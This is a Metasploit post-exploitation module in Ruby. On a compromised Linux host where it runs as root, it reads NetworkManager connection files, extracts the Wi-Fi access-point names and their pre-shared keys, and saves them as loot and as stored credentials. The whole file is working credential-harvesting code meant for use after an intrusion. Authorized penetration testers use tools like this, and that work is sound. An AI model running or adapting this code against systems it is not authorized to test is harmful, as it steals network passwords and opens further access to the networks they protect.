##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

require 'csv'

class MetasploitModule < Msf::Post
  include Msf::Post::File
  include Msf::Post::Linux::Priv
  include Msf::Post::Linux::System
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'Linux Gather NetworkManager 802-11-Wireless-Security Credentials',
        'Description' => %q{
          This module collects 802-11-Wireless-Security credentials such as
          Access-Point name and Pre-Shared-Key from Linux NetworkManager
          connection configuration files.
        },
        'License' => MSF_LICENSE,
        'Author' => ['Cenk Kalpakoglu'],
        'Platform' => ['linux'],
        'SessionTypes' => ['shell', 'meterpreter'],
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [],
          'SideEffects' => []
        }
      )
    )

    register_options([
      OptString.new('DIR', [true, 'The path for NetworkManager configuration files', '/etc/NetworkManager/system-connections/'])
    ])
  end

  def connections_directory
    datastore['DIR']
  end

  # NetworkManager writes GLib key files, which escape backslashes, leading spaces and control characters
  # https://docs.gtk.org/glib/struct.KeyFile.html
  def unescape_keyfile_value(value)
    escapes = { 's' => ' ', 't' => "\t", 'n' => "\n", 'r' => "\r", '\\' => '\\' }
    value.gsub(/\\([stnr\\])/) { escapes[Regexp.last_match(1)] }
  end

  def extract_psk_from_file(path)
    return if path.blank?

    print_status("Reading file #{path}")
    data = read_file(path)

    return if data.blank?

    data.each_line do |l|
      psk = l.chomp[/\Apsk\s*=\s*(.*)\z/, 1]
      next if psk.blank?

      return unescape_keyfile_value(psk)
    end

    nil
  end

  def run
    unless is_root?
      fail_with(Failure::NoAccess, 'You must run this module as root!')
    end

    connection_files = dir(connections_directory)

    if connection_files.blank?
      print_status('No network connections found')
      return
    end

    tbl = Rex::Text::Table.new({
      'Header' => '802-11-wireless-security',
      'Columns' => ['AccessPoint-Name', 'PSK'],
      'Indent' => 1
    })

    # Rex::Text::Table strips whitespace from cells, so keep the exact PSKs for the credentials
    psks = {}
    connection_files.each do |f|
      psk = extract_psk_from_file("#{connections_directory}/#{f}")
      # A PSK made only of spaces is valid, so don't use blank? here
      next if psk.nil? || psk.empty?

      psks[f] = psk
      tbl << [f, psk]
    end

    if tbl.rows.empty?
      print_status('No wireless PSKs found')
      return
    end

    print_line("\n#{tbl}")

    # Build the CSV from the exact PSKs, since tbl.to_csv collapses whitespace too
    csv = CSV.generate(force_quotes: true) do |rows|
      rows << tbl.columns
      psks.each { |name, psk| rows << [name, psk] }
    end

    p = store_loot(
      'linux.psk.creds',
      'text/csv',
      session,
      csv,
      'wireless_credentials.txt'
    )

    print_good("Credentials stored in: #{p}")

    psks.each do |user, password|
      create_credential(
        workspace_id: myworkspace_id,
        origin_type: :session,
        address: session.session_host,
        session_id: session_db_id,
        post_reference_name: refname,
        username: user,
        private_data: password,
        private_type: :password
      )
    end
  end
end
